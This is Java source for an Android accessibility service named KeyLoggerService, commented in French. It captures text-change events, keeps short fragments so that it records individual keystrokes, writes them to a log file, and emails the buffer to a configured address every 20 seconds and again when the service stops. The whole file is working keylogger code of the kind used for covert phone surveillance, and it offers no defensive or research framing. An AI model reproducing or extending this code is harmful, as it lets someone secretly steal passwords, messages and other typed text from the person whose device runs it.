package com.klsservices.keylogger;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.SharedPreferences;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;

import java.util.concurrent.atomic.AtomicBoolean;

public class KeyLoggerService extends AccessibilityService {

    private static final String TAG = "KLSService";
    private StringBuilder keyBuffer = new StringBuilder();
    private EmailSender emailSender;
    private SharedPreferences prefs;
    private volatile long lastSendTime = 0;
    private static final long SEND_INTERVAL = 20 * 1000; // Envoi toutes les 20 secondes

    // Interrupteur global : false = ne loggue plus rien
    public static volatile boolean loggingEnabled = true;
    private static volatile KeyLoggerService instance = null;

    // Dernier statut de config email, lu par MainActivity pour tv_status
    public static volatile String emailConfigStatus = "inconnu";
    public static final AtomicBoolean emailConfigured = new AtomicBoolean(false);

    public static KeyLoggerService getInstance() {
        return instance;
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        Log.d(TAG, "KeyLogger Service Connected");

        prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        emailSender = new EmailSender(this);

        // Diagnostic : verifier que les reglages email sont presents
        String from = prefs.getString("email_from", "");
        String to = prefs.getString("email_to", "");
        String pwd = prefs.getString("email_password", "");
        Log.d(TAG, "Settings check: from=" + (from.isEmpty() ? "<VIDE>" : from)
                + " to=" + (to.isEmpty() ? "<VIDE>" : to)
                + " password=" + (pwd.isEmpty() ? "<VIDE>" : "configure"));

        // NOTE volontaire : on n'appelle PAS setServiceInfo() ici.
        // La config du XML (accessibility_service_config.xml) fait foi ;
        // un setServiceInfo() manuel ecrasait la config et bloquait les evenements clavier.

        checkEmailConfig();
        checkAndSendEmail();
        Log.d(TAG, "Service pret - attente d'evenements clavier");
    }

    /** Recharge la configuration email (appele par MainActivity apres sauvegarde). */
    public void reloadSettings() {
        if (prefs != null) {
            checkEmailConfig();
            Log.d(TAG, "reloadSettings: emailConfigured=" + emailConfigured.get());
        }
    }

    /** Verifie et publie l'etat de la configuration email (pour tv_status). */
    private void checkEmailConfig() {
        String from = prefs.getString("email_from", "");
        String to = prefs.getString("email_to", "");
        String pwd = prefs.getString("email_password", "");

        if (from.isEmpty() || to.isEmpty() || pwd.isEmpty()) {
            emailConfigStatus = "non";
            emailConfigured.set(false);
        } else {
            emailConfigStatus = "oui";
            emailConfigured.set(true);
        }
    }

    public static boolean isEmailConfigured() {
        return emailConfigured.get();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        // Logging desactive : on ignore tous les evenements
        if (!loggingEnabled) {
            Log.d(TAG, "Event ignore (loggingEnabled=false)");
            return;
        }

        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence text = (event.getText() != null && !event.getText().isEmpty())
                    ? event.getText().get(0)
                    : null;

            if (text != null && text.length() > 0) {
                String charStr = text.toString();
                Log.d(TAG, "Evenement recu: fragment='" + charStr + "' len=" + charStr.length());

                // Filtre assoupli : on garde <= 3 caracteres (frappe clavier, y compris
                // certains evenements Samsung en 3 chars). Au-dela = collage/autofill.
                if (charStr.length() <= 3) {
                    keyBuffer.append(charStr);

                    // Envoi periodique (20 s max)
                    checkAndSendEmail();
                } else {
                    Log.d(TAG, "Fragment ignore (trop long, > 3 chars)");
                }
            }
        }
    }

    private void checkAndSendEmail() {
        long now = System.currentTimeMillis();

        if (keyBuffer.length() == 0) {
            Log.d(TAG, "checkAndSendEmail: buffer vide, rien a envoyer");
            return;
        }

        if (!emailConfigured.get()) {
            // Buffer non vide mais email non configure : ne pas envoyer, retenter la config
            checkEmailConfig();
            if (!emailConfigured.get()) {
                Log.w(TAG, "checkAndSendEmail: buffer non vide (" + keyBuffer.length()
                        + " chars) MAIS emails non configures - envoi ignore");
                return;
            }
        }

        boolean shouldSend;
        if (lastSendTime == 0) {
            // First ever send
            shouldSend = true;
        } else {
            shouldSend = (now - lastSendTime >= SEND_INTERVAL);
        }

        if (shouldSend) {
            Log.d(TAG, "checkAndSendEmail: DECLENCHEMENT envoi (" + keyBuffer.length() + " chars en buffer)");
            sendKeyLog();
        } else {
            Log.d(TAG, "checkAndSendEmail: attente, envoi dans ~"
                    + (SEND_INTERVAL - (now - lastSendTime)) / 1000 + "s");
        }
    }

    /** Flush le buffer vers fichier + email (utilisé par le bouton pause et onDestroy). */
    public void flushAndSend() {
        Log.d(TAG, "flushAndSend() demande (bouton/onDestroy), buffer=" + keyBuffer.length() + " chars");
        sendKeyLog();
    }

    private synchronized void sendKeyLog() {
        if (keyBuffer.length() == 0) {
            Log.d(TAG, "sendKeyLog: buffer vide, nothing to do");
            return;
        }

        String log = keyBuffer.toString();
        keyBuffer = new StringBuilder();
        lastSendTime = System.currentTimeMillis();

        Log.d(TAG, "sendKeyLog: AVANT envoi - " + log.length() + " chars, contenu='"
                + (log.length() > 60 ? log.substring(0, 60) + "..." : log) + "'");

        // Save to file
        LogWriter.saveLog(this, log);

        // Send by email
        emailSender.sendEmail(log);

        Log.d(TAG, "sendKeyLog: APRES envoi - email lance pour " + log.length() + " chars");
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "KeyLogger Service Interrupted");
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        // Flush remaining buffer before destroying
        if (keyBuffer.length() > 0) {
            sendKeyLog();
        }
        instance = null;
        Log.d(TAG, "KeyLogger Service Destroyed");
    }
}